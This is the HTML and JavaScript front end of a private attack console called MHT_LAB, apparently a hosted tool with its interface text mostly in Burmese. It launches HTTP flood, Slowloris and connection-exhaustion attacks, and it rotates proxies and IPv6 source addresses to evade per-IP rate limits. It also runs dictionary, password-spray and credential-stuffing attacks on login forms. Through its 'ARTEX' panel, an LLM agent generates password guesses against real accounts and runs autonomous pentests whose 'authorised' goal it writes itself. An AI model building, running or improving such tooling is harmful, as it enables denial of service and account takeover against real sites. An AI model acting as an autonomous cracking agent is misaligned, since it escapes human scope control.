      <button class="btn-sm" id="authOut" style="display:none;text-transform:uppercase">sign out</button>
    </div>
  </div>
</div>
<canvas id="rain"></canvas>
<div class="grid"></div>
<div class="scan"></div>
<div class="vignette"></div>
<div class="topline"></div>

<div class="wrap">

  <header>
    <div>
      <div class="logo"><svg class="mark" viewBox="0 0 64 64" aria-hidden="true"><defs><linearGradient id="hmark-g" x1="0.15" y1="0" x2="0.45" y2="1"><stop offset="0" stop-color="#c8fff0"/><stop offset=".3" stop-color="#00ff9c"/><stop offset="1" stop-color="#008a56"/></linearGradient><radialGradient id="hmark-bg" cx="50%" cy="30%" r="75%"><stop offset="0" stop-color="#1a5240"/><stop offset="1" stop-color="#071310"/></radialGradient></defs><rect width="64" height="64" rx="14" fill="url(#hmark-bg)"/><rect x="1" y="1" width="62" height="62" rx="13" fill="none" stroke="#00ff9c" stroke-width="1.6" stroke-opacity=".34"/><polygon points="13.5,48.5 13.5,11.5 22.6,11.5 32,29.6 41.4,11.5 50.5,11.5 50.5,48.5 42.4,48.5 42.4,26.6 32,54 21.6,26.6 21.6,48.5" fill="url(#hmark-g)"/></svg><span class="word">MHT<span class="brk">_</span>LAB<span class="blink">_</span></span></div>
      <div class="sub">LOAD &amp; AUTH TESTING CONSOLE · PRIVATE TUNNEL</div>
    </div>
    <div class="hdr-right">
      <div class="pill" id="axPill" title="ARTEX engine"><span class="live" id="axDot"></span><span id="axTxt">artex ?</span></div>
      <div class="pill" id="stateTag"><span class="live" id="dot"></span><span id="stateTxt">idle</span></div>
      <div class="acct" id="userChip" style="display:none">
        <button class="pill acct-btn" id="acctBtn" type="button" title="account"><img id="userPic" alt=""><svg id="userIco" width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg><span>account</span><span class="caret">▾</span></button>
        <div class="acct-menu" id="acctMenu" hidden>
          <button type="button" id="acctMember" style="display:none">member စီမံခန့်ခွဲမှု</button>
          <button type="button" id="acctSignOut">sign out</button>
        </div>
      </div>
      <input id="token" placeholder="access token" autocomplete="off" spellcheck="false">
    </div>
  </header>

  <div class="termbar">
    <span class="p">root@mht</span><span>:~$</span>
    <span>./lab --target</span><b id="targetShow">—</b><span class="caret">▌</span>
    <span class="sp" id="uptimeShow"></span>
  </div>

  <div class="tabs">
    <div class="tab on" data-tab="ddos">[ ddos ]</div>
    <div class="tab" data-tab="brute">[ brute ]</div>
    <div class="tab" data-tab="artex">[ artex ]</div>
  </div>

  <div class="grid2" id="mainGrid">
    <!-- ---------- config ---------- -->
    <div>
      <div class="card" id="panel-ddos">
        <h2>attack_vector</h2>

        <label>Target URL</label>
        <input id="url" placeholder="https://your-site.com/" value="" spellcheck="false">

        <div class="row">
          <div>
            <label>Mode</label>
            <select id="mode">
              <option value="http">HTTP Flood (GET/POST)</option>
              <option value="slowloris">Slowloris (half-open)</option>
              <option value="conn">Connection Exhaustion</option>
              <option value="mixed">Mixed (all three)</option>
            </select>
          </div>
          <div>
            <label>Method</label>
            <select id="method">
              <option>GET</option>
              <option>POST</option>
            </select>
          </div>
        </div>

        <div class="row3">
          <div><label>Threads</label><input id="threads" type="number" value="50" min="1" max="500"></div>
          <div><label>Duration (s)</label><input id="duration" type="number" value="60" min="0"></div>
          <div><label>Sockets/w</label><input id="sockets" type="number" value="10" min="1" max="200"></div>
        </div>

        <label>POST body (optional)</label>
        <input id="body" placeholder="a=1&amp;b=2" spellcheck="false">

        <label>Proxy pool (optional) — တစ်ကြောင်းတစ်ခု</label>
        <textarea id="proxies" placeholder="http://127.0.0.1:8081&#10;http://user:pass@10.0.0.5:3128&#10;socks5h://127.0.0.1:9050" spellcheck="false" style="min-height:52px"></textarea>

        <div class="row">
          <div><label>IPv6 prefix</label><input id="ipv6" placeholder="2001:db8:abcd::/64" spellcheck="false"></div>
          <div><label>Addresses</label><input id="ipv6count" type="number" value="100" min="1" max="5000"></div>
        </div>
        <div class="hint">Proxy pool ဗလာထားပြီး IPv6 prefix ထည့်ရင် source address တွေကို လှည့်တယ် — VPS မှာ <code style="color:#2f463b">sysctl -w net.ipv6.ip_nonlocal_bind=1</code> လိုတယ်။</div>

        <div class="chk"><input type="checkbox" id="buster" checked><label for="buster">cache buster &nbsp;<code style="color:#2f463b">?_=random</code></label></div>

        <button class="btn-run" id="runDdos">execute</button>
        <button class="btn-stop" id="stopBtn" disabled>abort</button>
        <div class="hint">Threads များလေ load များလေ။ ကိုယ့် bandwidth ကိုလည်း စားတယ်။</div>
      </div>

      <div class="card" id="panel-presets" style="margin-top:14px">
        <h2>presets</h2>
        <div class="presets">
          <button class="btn-sm pset" data-t="10" data-d="10" data-m="http">baseline · 10×10s</button>
          <button class="btn-sm pset" data-t="50" data-d="20" data-m="http">ramp · 50×20s</button>
          <button class="btn-sm pset" data-t="8"  data-d="20" data-m="http">rate-limit probe</button>
          <button class="btn-sm pset" data-t="5"  data-d="60" data-m="slowloris">slowloris · 5×60s</button>
        </div>
        <div class="hint">Preset နှိပ်ရင် thread / duration / mode ကို အလိုအလျောက် ဖြည့်ပေးတယ်။</div>
      </div>

      <div class="card" id="panel-brute" style="display:none">
        <h2>auth_bruteforce</h2>

        <label>Login URL (POST endpoint)</label>
        <input id="burl" placeholder="https://your-site.com/" spellcheck="false">

        <div class="row">
          <div><label>User field</label><input id="ufield" placeholder="auto-detect" spellcheck="false"></div>
          <div><label>Pass field</label><input id="pfield" placeholder="auto-detect" spellcheck="false"></div>
        </div>
        <div class="hint">ဗလာ ထားရင် login page ကနေ field name ကို အလိုအလျောက် ရှာတယ်</div>

        <label>Engine</label>
        <select id="bfengine">
          <option value="local">local — fast HTTP engine</option>
          <option value="artex">artex — ARTEX agent (LLM driven)</option>
          <option value="hybrid">hybrid — local engine → ARTEX verify</option>
          <option value="artex_auto">artex auto — ARTEX ကိုယ်တိုင် username/password ဖန်တီးစမ်း</option>
        </select>
        <div class="hint" id="bfengineHint">local: site server ကနေ တိုက်ရိုက် — မြန်၊ bulk အတွက်။ artex: VPS sandbox worker က run တယ် — success detection / CSRF / form logic ကို agent က ဆင်ခြင်တွေးတယ်၊ နှေးတယ်၊ LLM token ကုန်တယ်။ hybrid: local engine က wordlist အကုန် မြန်မြန် စမ်းပြီး hit တွေ့ရင် ARTEX agent ကို verify + finding မှတ်ခိုင်းတယ် — hit မတွေ့ရင် ARTEX task မဖန်တီးဘူး။ account တစ်ခုအတွက် password တစ်ခုမှန်သွားရင် အဲ့ account ရဲ့ ကျန်တဲ့ password တွေကို ကျော်ပြီး ဆက်မစမ်းတော့ဘူး (မှန်တဲ့ username : password ကို credentials_found မှာ မှတ်ထားတယ်)။ artex auto: ARTEX agent က password စာရင်းကို ကိုယ်တိုင်ဖန်တီးပြီး စမ်းတယ် — Usernames အကွက်မှာ username အစစ်တွေ ထည့်ထားရင် အားလုံးကို တစ်ခုချင်းစီ မှန်တဲ့ password ရတဲ့အထိ စမ်းတယ် (80 မှာ ရပ်မသွားဘူး၊ Max guesses အထိ)၊ username ဗလာထားရင် username တွေကိုပါ ARTEX ကိုယ်တိုင် ဖန်တီးတယ်။ တစ်ခုမှန်‌သွားတာနဲ့ အဲ့ account ကိုကျော်ပြီး finding + သက်သေ traffic မှတ်တယ် (၅–၁၅ မိနစ်လောက် ကြာနိုင်တယ်)။</div>

        <div class="row">
          <div>
            <label>Strategy</label>
            <select id="bfmode">
              <option value="dictionary">Dictionary (user × pass)</option>
              <option value="spray">Password Spray</option>
              <option value="stuffing">Credential Stuffing</option>
            </select>
          </div>
          <div><label>Delay (s)</label><input id="delay" type="number" value="0" step="0.1" min="0"></div>
        </div>

        <label id="usersLbl">Usernames — တစ်ကြောင်းတစ်ယောက်</label>
        <textarea id="users" placeholder="admin&#10;moehtetthar5" spellcheck="false"></textarea>

        <label id="passesLbl">Passwords — တစ်ကြောင်းတစ်ခု</label>
        <textarea id="passes" placeholder="123456&#10;password&#10;admin" spellcheck="false"></textarea>

        <div id="autoHintWrap" style="display:none">
          <label>Context hints (optional) — site/company name, owner, သင်သိထားတဲ့ အချက်အလက်</label>
          <input id="autohint" placeholder="" spellcheck="false">
          <div class="row">
            <div><label>Max guesses</label><input id="automax" type="number" value="1200" min="20" max="5000" step="50"></div>
            <div><label>Timeout (s)</label><input id="autotimeout" type="number" value="900" min="120" step="60"></div>
          </div>
          <div class="hint">artex auto မှာ Usernames အကွက်ထဲ ထည့်ထားတဲ့ဟာတွေက <b>အစစ်အကောင့်တွေ</b>အဖြစ် သတ်မှတ်ပြီး အားလုံးကို မစမ်းဘဲ မရပ်ဘူး — ARTEX က password စာရင်းကို ကိုယ်တိုင် ဖန်တီးပြီး username တစ်ခုချင်းစီအတွက် မှန်တဲ့ password ရတဲ့အထိ (သို့) Max guesses ပြည့်တဲ့အထိ စမ်းတယ်။ Usernames ဗလာထားရင်တော့ username တွေကိုပါ ARTEX ကိုယ်တိုင် ဖန်တီးမယ်။ Passwords အကွက်က optional seed ပဲ။</div>
        </div>

        <div class="row">
          <div><label>Threads</label><input id="bthreads" type="number" value="5" min="1" max="100"></div>
          <div><label>Success marker</label><input id="marker" placeholder="Logout" spellcheck="false"></div>
        </div>

        <div class="chk"><input type="checkbox" id="csrf" checked><label for="csrf">auto CSRF token &nbsp;<span style="color:#2f463b">yii2 / laravel / django</span></label></div>

        <div style="display:flex;gap:8px;margin-top:12px">
          <button class="btn-sm" id="loadPass">load_wordlist</button>
          <button class="btn-sm" id="loadUser">load_users</button>
        </div>

        <button class="btn-run" id="runBrute">execute</button>
        <div class="hint">Marker ထည့်ရင် ပိုတိကျတယ် — login ပြီးရင် ပေါ်တဲ့ "Logout" စာသား။</div>
      </div>
    </div>

    <!-- ---------- output ---------- -->
    <div class="card">
      <h2>live_output</h2>

      <div class="stats">
        <div class="stat"><div class="k">requests</div><div class="v" id="sTotal">0</div></div>
        <div class="stat"><div class="k">rps</div><div class="v warn" id="sRps">0</div></div>
        <div class="stat"><div class="k">ok</div><div class="v ok" id="sOk">0</div></div>
        <div class="stat"><div class="k">errors</div><div class="v bad" id="sErr">0</div></div>
      </div>

      <div class="stats">
        <div class="stat"><div class="k">p50</div><div class="v" id="sP50">0<small>ms</small></div></div>
        <div class="stat"><div class="k">p95</div><div class="v" id="sP95">0<small>ms</small></div></div>
        <div class="stat"><div class="k">timeouts</div><div class="v" id="sTo">0</div></div>
        <div class="stat"><div class="k">attempts</div><div class="v" id="sAtt">0</div></div>
      </div>

      <canvas id="chart" width="900" height="220"></canvas>

      <div class="codes" id="codes"></div>

      <h2 style="margin-top:20px">egress_rotation</h2>
      <div class="codes" id="egress"><div class="code">off — single IP</div></div>

      <h2 style="margin-top:20px">event_stream</h2>
      <div class="log" id="log"><div>awaiting command</div></div>

      <h2 style="margin-top:20px">credentials_found</h2>
      <div class="log" id="hits" style="height:76px"><div>—</div></div>
    </div>
  </div>

  <!-- ---------- artex console bridge ---------- -->
  <div id="artexWrap" style="display:none">
    <div class="grid2">
      <div>
        <div class="card">
          <h2>artex_engine</h2>
          <div class="codes" id="axStatus"><div class="code">checking…</div></div>
          <label style="margin-top:14px">ARTEX console URL (browser)</label>
          <input id="axConsole" placeholder="http://127.0.0.1:8787" spellcheck="false">
          <div style="display:flex;gap:8px;margin-top:12px;flex-wrap:wrap">
            <a class="btn-sm" id="axOpen" href="#" target="_blank" rel="noopener">open ARTEX console ↗</a>
            <button class="btn-sm" id="axRefresh" style="text-transform:uppercase">refresh</button>
          </div>
          <div class="hint" id="axHint"></div>
        </div>

        <div class="card" style="margin-top:14px">
          <h2>artex_task</h2>
          <label>Target URL</label>
          <input id="axUrl" placeholder="https://your-site.com/" spellcheck="false">
          <div class="row">
            <div><label>Task name</label><input id="axName" placeholder="auto" spellcheck="false"></div>
            <div><label>Timeout (s)</label><input id="axTimeout" type="number" value="0" min="0"></div>
          </div>
          <label>Goal</label>
          <textarea id="axGoal" placeholder="blank = auto-compose an authorised assessment goal" spellcheck="false" style="min-height:74px"></textarea>
          <div class="chk"><input type="checkbox" id="axSeed"><label for="axSeed">seed first intent &nbsp;<span style="color:#2f463b">skip first planner wait</span></label></div>
          <button class="btn-run" id="axLaunch">launch autonomous pentest</button>
          <div id="axLaunchMsg" style="margin-top:8px;font-size:11px;color:var(--dim)">— ready · Target URL ထည့်ပြီး launch နှိပ်ပါ (သို့) Enter နှိပ်ပါ</div>
          <div class="hint">ဒီ card က ARTEX agent ကို <b>ကိုယ်ပိုင် goal</b> ပေးပြီး autonomous task တစ်ခု တိုက်ရိုက် launch လုပ်ဖို့ပါ — Target URL ထည့်ပြီး (Goal ဗလာထားရင်) ARTEX ကိုယ်တိုင် authorised assessment goal ရေးဆွဲပြီး recon → vuln testing → report အထိ ကိုယ်တိုင် လုပ်တယ်။ Task name / Timeout(s) / Goal ကို လိုသလို ပြင်နိုင်တယ် (Timeout 0 = default)။ Password spray / weak-credential auto-crack / verify လုပ်ချင်ရင် <b>Brute tab</b> က engine တွေကို သုံးပါ — ဒီ card က ယေဘုယျ pentest task တွေအတွက်။ Enter နှိပ်လည်း launch ဖြစ်တယ်။</div>
        </div>
      </div>

      <div>
        <div class="card">
          <h2>artex_tasks</h2>
          <div class="log" id="axTasks" style="height:196px"><div>—</div></div>
          <div class="hint">Task ကို click ရင် findings ကို အဲ့ task အတွက်ပဲ စစ်ပြတယ်။ pause / resume / delete ကို inline နှိပ်လို့ရတယ်။</div>
        </div>
        <div class="card" style="margin-top:14px">
          <div style="display:flex;align-items:center;justify-content:space-between;gap:8px;margin-bottom:10px">
            <h2 style="margin-bottom:0">artex_live</h2>
            <span id="axLiveTask" style="font-size:10px;color:var(--dim);text-align:right;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;max-width:62%">—</span>
          </div>
          <div class="log" id="axLive" style="height:auto;min-height:34px;max-height:150px;overflow-y:auto;font-size:10.5px;line-height:1.55"><div style="color:var(--dim)">no running task</div></div>
          <div class="hint">Run နေတဲ့ task (သို့) ရွေးထားတဲ့ task ရဲ့ ARTEX agent လက်ရှိ လုပ်ဆောင်ချက် — ဘယ် tool နဲ့ ဘာကို စမ်းနေလဲ / ဘာတွေ့ထားလဲ။ ၄ စက္ကန့်တစ်ခါ refresh ဖြစ်တယ်၊ scroll ဆွဲကြည့်လို့ရတယ်။ Result ထွက်ရင် artex_findings မှာ ပေါ်တယ်။</div>
        </div>
        <div class="card" style="margin-top:14px">
          <div style="display:flex;align-items:center;justify-content:space-between;gap:8px;margin-bottom:16px">
            <h2 style="margin-bottom:0">artex_findings</h2>
            <div class="ax-lang" id="axLang"><button type="button" data-lang="en">EN</button><button type="button" data-lang="my">မြန်မာ</button></div>
          </div>
          <div class="log" id="axFindings" style="height:230px"><div>—</div></div>
          <div class="hint">Finding ကို click ရင် report, evidence, bound traffic (request/response) တွေကို popup ထဲမှာ အသေးစိတ် ကြည့်လို့ရတယ်။ EN / မြန်မာ နှိပ်ရင် စာသားတွေကို ဘာသာပြန်ပြီး ဖတ်လို့ရတယ်။</div>
        </div>
      </div>
    </div>
  </div>

  <div id="axModal" class="ax-modal" hidden>
    <div class="ax-modal-card">
      <div class="ax-modal-head">
        <div class="ax-modal-title" id="axmTitle">…</div>
        <button class="ax-x" id="axmClose" type="button">close ✕</button>
      </div>
      <div class="codes" id="axmMeta"></div>
      <div id="axmBody"></div>
    </div>
  </div>

  <!-- ---------- members (admin only) ---------- -->
  <div id="membersWrap" style="display:none">
    <div class="card" style="max-width:760px;margin:0 auto">
      <h2>Member စီမံခန့်ခွဲမှု</h2>
      <div class="hint">Gmail နဲ့ ဝင်ထားတဲ့ member တွေကို ခွင့်ပြု / ပယ် လုပ်နိုင်ပါတယ်။</div>
      <div class="mstat">
        <div class="box"><b id="mCountPending">0</b><span>စောင့်ဆိုင်းဆဲ</span></div>
        <div class="box"><b id="mCountApproved">0</b><span>ခွင့်ပြုပြီး</span></div>
        <div class="box"><b id="mCountRejected">0</b><span>ပယ်ထား</span></div>
      </div>
      <div class="madd">
        <input id="mAddEmail" placeholder="Gmail လိပ်စာ ရိုက်ထည့်ပါ" autocomplete="off" spellcheck="false">
        <button class="btn-run" id="mAddBtn" style="margin:0;min-width:100px">ထည့်မည်</button>
      </div>
      <div id="mList"><div class="hint">loading…</div></div>
    </div>
  </div>

  <footer>
    <span>mht_lab · v2 · artex bridge</span>
    <span>127.0.0.1:8080</span>
  </footer>

  <div class="notice" style="margin:18px 0 0">
    ကိုယ်ပိုင် server / ခွင့်ပြုချက်ရှိတဲ့ target ပေါ်မှာပဲ သုံးပါ။ Rotation မဖွင့်ထားရင် traffic က ဒီ machine ရဲ့ IP တစ်ခုတည်းကနေ ထွက်တယ် — per-IP rate limit ကို ချက်ချင်း ထိတယ်။ Proxy pool ဒါမှမဟုတ် IPv6 prefix ထည့်ရင် egress က လှည့်သွားတယ်။
  </div>
</div>

<script>
/* ---------------- matrix rain ---------------- */
(function(){
  const cv = document.getElementById('rain');
  const cx = cv.getContext('2d');
  let cols, drops, fs = 15;
  const glyphs = 'アカサタナハマヤラワ0123456789ABCDEF<>/\\|=+*#$%&@'.split('');
  function size(){
    cv.width = window.innerWidth; cv.height = window.innerHeight;
    cols = Math.floor(cv.width / fs);
    drops = new Array(cols).fill(0).map(() => Math.random() * (cv.height / fs));
  }
  size();
  window.addEventListener('resize', size);
  let last = 0;
  function tick(t){
    if(t - last > 92){
      last = t;
      cx.fillStyle = 'rgba(5,7,10,.16)';
      cx.fillRect(0,0,cv.width,cv.height);
      cx.font = fs + 'px ui-monospace,Menlo,monospace';
      for(let i=0;i<cols;i++){
        const ch = glyphs[(Math.random()*glyphs.length)|0];
        const x = i*fs, y = drops[i]*fs;
        cx.fillStyle = Math.random() > .985 ? '#d8fff0' : '#00ff9c';
        cx.fillText(ch, x, y);
        if(y > cv.height && Math.random() > .975) drops[i] = 0;
        drops[i]++;
      }
    }
    requestAnimationFrame(tick);
  }
  requestAnimationFrame(tick);
})();

/* ---------------- app ---------------- */
const $ = id => document.getElementById(id);
let tab = 'ddos';

let fbAuth = null, fbUser = null, fbCfg = null, fbEnabled = false, mData = null;

$('token').value = localStorage.getItem('lab_token') || '';
$('token').onchange = () => localStorage.setItem('lab_token', $('token').value.trim());

function loadScript(src){
  return new Promise((res, rej) => {
    const s = document.createElement('script');
    s.src = src; s.async = true;
    s.onload = res; s.onerror = () => rej(new Error('load failed: ' + src));
    document.head.appendChild(s);
  });
}

async function apiFetch(path, opts){
  opts = opts || {};
  const h = Object.assign({}, opts.headers || {});
  const t = localStorage.getItem('lab_token');
  if(t && !fbEnabled) h['X-Lab-Token'] = t;
  if(fbUser){
    try{ h['Authorization'] = 'Bearer ' + await fbUser.getIdToken(); }catch(e){}
  }
  opts.headers = h;
  const r = await fetch(path, opts);
  if(r.status === 401 && fbEnabled && fbUser && !path.startsWith('/api/auth/')){
    // token rejected mid-session → refresh once (throttled, never a reload loop)
    const last = +(sessionStorage.getItem('auth_reload_at') || 0);
    if(Date.now() - last > 15000){
      sessionStorage.setItem('auth_reload_at', String(Date.now()));
      location.reload();
    }
  }
  return r;
}

function showTab(name){
  tab = name;
  document.querySelectorAll('.tab').forEach(x => x.classList.toggle('on', x.dataset.tab === name));
  $('panel-ddos').style.display = tab === 'ddos' ? '' : 'none';
  $('panel-brute').style.display = tab === 'brute' ? '' : 'none';
  $('panel-presets').style.display = tab === 'ddos' ? '' : 'none';
  const inPanel = (tab === 'artex' || tab === 'members');
  $('mainGrid').style.display = inPanel ? 'none' : '';
  $('artexWrap').style.display = tab === 'artex' ? '' : 'none';
  $('membersWrap').style.display = tab === 'members' ? '' : 'none';
  try{ history.replaceState(null, '', '#' + tab); }catch(e){}
  if(tab === 'artex'){ axSyncInputs(); axPoll(); }
  else { const am = $('axModal'); if(am) am.hidden = true; }
  if(tab === 'members'){ mLoad(); }
}
document.querySelectorAll('.tab').forEach(t => t.onclick = () => showTab(t.dataset.tab));

/* ---------------- collapsible hints ---------------- */
(function initHints(){
  document.querySelectorAll('.hint').forEach(el => {
    if(el.id === 'axHint' || el.closest('#mList')) return;   // dynamic status lines stay visible
    const html = el.innerHTML.trim();
    if(!html) return;
    const box = document.createElement('div'); box.className = 'hintbox';
    const btn = document.createElement('button');
    btn.type = 'button'; btn.className = 'hint-toggle'; btn.textContent = '>';
    btn.setAttribute('aria-expanded', 'false'); btn.title = 'အသေးစိတ် ကြည့်ရန်';
    const body = document.createElement('div'); body.className = 'hint-body'; body.innerHTML = html; body.hidden = true;
    box.appendChild(btn); box.appendChild(body);
    el.replaceWith(box);
    btn.addEventListener('click', () => {
      const open = body.hidden;
      body.hidden = !open;
      btn.classList.toggle('open', open);
      btn.setAttribute('aria-expanded', String(open));
    });
  });
  document.body.classList.add('hints-ready');
})();

async function post(path, data){
  const r = await apiFetch(path, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(data||{})});
  return r.json();
}

$('runDdos').onclick = async () => {
  const cfg = {
    url: $('url').value.trim(),
    mode: $('mode').value,
    method: $('method').value,
    threads: +$('threads').value,
    duration: +$('duration').value,
    sockets: +$('sockets').value,
    body: $('body').value,
    cache_buster: $('buster').checked,
    proxies: $('proxies').value,
    ipv6_prefix: $('ipv6').value,
    ipv6_count: +$('ipv6count').value,
    verify_tls: false
  };
  if(!cfg.url) return alert('URL ထည့်ပါ');
  const res = await post('/api/start', cfg);
  if(!res.ok) alert(res.error);
  else { $('stopBtn').disabled = false; }
};

$('bfengine').onchange = () => {
  const auto = $('bfengine').value === 'artex_auto';
  $('autoHintWrap').style.display = auto ? '' : 'none';
  $('usersLbl').textContent = auto ? 'Usernames — အစစ်အကောင့်များ (ထည့်ရင် အားလုံးကို စမ်းမယ် · ဗလာထားလည်းရ)' : 'Usernames — တစ်ကြောင်းတစ်ယောက်';
  $('passesLbl').textContent = auto ? 'Passwords — seed hints (optional)' : 'Passwords — တစ်ကြောင်းတစ်ခု';
};

$('runBrute').onclick = async () => {
  const cfg = {
    url: $('burl').value.trim(),
    mode: 'brute',
    bf_mode: $('bfmode').value,
    user_field: $('ufield').value,
    pass_field: $('pfield').value,
    usernames: $('users').value,
    passwords: $('passes').value,
    threads: +$('bthreads').value,
    delay: +$('delay').value,
    success_marker: $('marker').value,
    auto_csrf: $('csrf').checked,
    auto_fields: true,
    verify_tls: false
  };
  if(!cfg.url) return alert('Login URL ထည့်ပါ');
  const engine = $('bfengine').value;
  if(engine === 'artex_auto'){
    const ax = await post('/api/artex/autocrack', Object.assign({}, cfg, {
      hint: $('autohint').value,
      max_guesses: +$('automax').value || 1200,
      timeout_seconds: +$('autotimeout').value || 900
    }));
    if(!ax.ok){ return alert(ax.error || 'ARTEX error'); }
    const nUsers = (cfg.usernames || '').split('\n').filter(x => x.trim()).length;
    alert('ARTEX auto task #' + (ax.task && ax.task.id || '?') + ' ဖန်တီးပြီ — ' + (nUsers ? (nUsers + ' ခုသော username အားလုံးကို password စာရင်းနဲ့ စမ်းမယ်') : 'username/password ကို ARTEX ကိုယ်တိုင် ဖန်တီးစမ်းမယ်') + ' — [ artex ] tab မှာ progress / findings ကြည့်ပါ' + (ax.scope_warning ? ('\n\n⚠ ' + ax.scope_warning) : ''));
    showTab('artex');
    return;
  }
  if(!cfg.usernames.trim() || !cfg.passwords.trim()) return alert('username / password ထည့်ပါ');
  if(engine === 'artex'){
    const ax = await post('/api/artex/spray', cfg);
    if(!ax.ok){ return alert(ax.error || 'ARTEX error'); }
    alert('ARTEX task #' + (ax.task && ax.task.id || '?') + ' ဖန်တီးပြီ — [ artex ] tab မှာ progress / findings ကြည့်ပါ' + (ax.scope_warning ? ('\n\n⚠ ' + ax.scope_warning) : ''));
    showTab('artex');
    return;
  }
  window.__hybrid = null;
  const res = await post('/api/start', cfg);
  if(!res.ok) alert(res.error);
  else {
    $('stopBtn').disabled = false;
    if(engine === 'hybrid') window.__hybrid = {cfg, t0: Date.now(), wasActive: false, launched: false};
  }
};

$('stopBtn').onclick = async () => { await post('/api/stop', {}); $('stopBtn').disabled = true; };

document.querySelectorAll('.pset').forEach(b => b.onclick = () => {
  $('threads').value  = b.dataset.t;
  $('duration').value = b.dataset.d;
  $('mode').value     = b.dataset.m;
  document.querySelectorAll('.pset').forEach(x => x.style.borderColor = '');
  b.style.borderColor = 'var(--green)';
  b.style.color = 'var(--green)';
});

$('loadPass').onclick = async () => {
  const r = await apiFetch('/api/wordlist?name=passwords'); const j = await r.json();
  if(j.ok) $('passes').value = j.lines.join('\n');
};
$('loadUser').onclick = async () => {
  const r = await apiFetch('/api/wordlist?name=users'); const j = await r.json();
  if(j.ok) $('users').value = j.lines.join('\n');
};

/* ---------------- chart ---------------- */
const cv = $('chart'), ctx = cv.getContext('2d');
function draw(samples){
  const w = cv.width, h = cv.height;
  ctx.clearRect(0,0,w,h);

  ctx.strokeStyle = 'rgba(22,35,43,.9)'; ctx.lineWidth = 1;
  for(let i=0;i<=4;i++){ const y=h*i/4; ctx.beginPath(); ctx.moveTo(0,y); ctx.lineTo(w,y); ctx.stroke(); }

  if(!samples.length) return;
  const max = Math.max(...samples, 1);

  const pts = samples.map((v,i) => {
    const x = i*(w/Math.max(samples.length-1,1));
    const y = h - (v/max)*(h-14) - 7;
    return [x,y];
  });

  // fill
  ctx.beginPath();
  pts.forEach(([x,y],i) => i ? ctx.lineTo(x,y) : ctx.moveTo(x,y));
  ctx.lineTo(w,h); ctx.lineTo(0,h); ctx.closePath();
  const g = ctx.createLinearGradient(0,0,0,h);
  g.addColorStop(0,'rgba(0,255,156,.26)');
  g.addColorStop(1,'rgba(0,255,156,0)');
  ctx.fillStyle = g; ctx.fill();

  // line
  ctx.beginPath();
  pts.forEach(([x,y],i) => i ? ctx.lineTo(x,y) : ctx.moveTo(x,y));
  ctx.strokeStyle = '#00ff9c'; ctx.lineWidth = 2;
  ctx.shadowColor = 'rgba(0,255,156,.75)'; ctx.shadowBlur = 9;
  ctx.stroke();
  ctx.shadowBlur = 0;

  // head dot
  const [hx,hy] = pts[pts.length-1];
  ctx.beginPath(); ctx.arc(hx,hy,2.8,0,Math.PI*2);
  ctx.fillStyle = '#d8fff0'; ctx.fill();
}

/* ---------------- poll ---------------- */
async function poll(){
  if(!window.__started) return;          // wait until auth resolved (gate → app)
  try{
    const s = await (await apiFetch('/api/stats')).json();
    if(!s || s.ok === false || typeof s.total === 'undefined') return;
    $('sTotal').textContent = s.total;
    $('sRps').textContent = s.rps;
    $('sOk').textContent = s.ok;
    $('sErr').textContent = s.err;
    $('sP50').innerHTML = s.p50 + '<small>ms</small>';
    $('sP95').innerHTML = s.p95 + '<small>ms</small>';
    $('sTo').textContent = s.timeout;
    $('sAtt').textContent = s.attempts;
    $('dot').className = 'live' + (s.active ? ' on' : '');
    $('stateTxt').textContent = s.active ? (s.mode + ' running') : 'idle';
    $('targetShow').textContent = s.target || '—';
    $('uptimeShow').textContent = s.active ? s.uptime + 's elapsed' : '';
    if(s.active) $('stopBtn').disabled = false;

    $('codes').innerHTML = Object.entries(s.codes).map(([k,v]) =>
      `<div class="code">${k} <b>${v}</b></div>`).join('');

    if(s.egress_total){
      $('egress').innerHTML =
        `<div class="code">live <b>${s.egress_healthy}/${s.egress_total}</b></div>` +
        `<div class="code">switches <b>${s.rotations}</b></div>` +
        s.egress_state.slice(0,8).map(e =>
          `<div class="code">${e.label} <b>${e.ok}</b>` +
          (e.fail ? `<span style="color:#ff3355"> /${e.fail}</span>` : '') +
          (e.state !== 'ready' ? ` <span style="color:#ffc14d">${e.state}</span>` : '') +
          `</div>`).join('');
    } else {
      $('egress').innerHTML = '<div class="code">off — single IP</div>';
    }

    $('log').innerHTML = s.events.length
      ? s.events.map(e => `<div>${e.t}  ${e.msg}</div>`).join('')
      : '<div>awaiting command</div>';

    $('hits').innerHTML = s.found.length
      ? s.found.map(f => `<div class="hit">✔ <b>${esc(f.user)} : ${esc(f.pass)}</b>` +
          (f.note ? `<span class="hit-why">${esc(f.note)}</span>` : '') + `</div>`).join('') +
        (s.skipped ? `<div class="hit-why">↷ ${s.skipped} စမ်းသပ်မှု ကျော်ထားတယ် — မှန်ပြီးသား account တွေရဲ့ ကျန်တဲ့ password တွေကို ထပ်မစမ်းတော့ဘူး</div>` : '')
      : '<div>—</div>';

    if(window.__hybrid){
      const H = window.__hybrid;
      if(s.active) H.wasActive = true;
      else if(!H.launched && (H.wasActive || Date.now() - H.t0 > 1500)){
        H.launched = true; window.__hybrid = null;
        if(!s.found.length){ alert('local engine မှာ credential hit မတွေ့ဘူး — ARTEX verify မလိုအပ်ပါ'); return; }
        const ax = await post('/api/artex/verify', Object.assign({}, H.cfg, {
          hits: s.found.map(f => ({user: f.user, pass: f.pass, note: f.note || ''}))
        }));
        if(!ax.ok){ alert(ax.error || 'ARTEX error'); return; }
        alert('local hit ' + s.found.length + ' ခု — ARTEX task #' + (ax.task && ax.task.id || '?') + ' က verify လုပ်ပြီး finding မှတ်မယ် — [ artex ] tab' + (ax.scope_warning ? ('\n\n⚠ ' + ax.scope_warning) : ''));
        showTab('artex');
        return;
      }
    }

    draw(s.samples);
  }catch(e){}
}
setInterval(poll, 700);
poll();

/* ---------------- artex bridge ---------------- */
let axSel = '';
let axData = null;
let axBusy = false;

/* ---- finding translation (EN <-> မြန်မာ) ---- */
let axLang = (localStorage.getItem('axLang') === 'my') ? 'my' : 'en';
const axTr = {};            // "lang|fid|field" -> translated text
let axTrBusy = false;
let axTrFailAt = 0;
let axTrErr = '';
let axModalData = null;     // {fid, f, binds} for the open finding modal
let axModalSig = '';        // signature of the last painted modal (skip needless repaints)

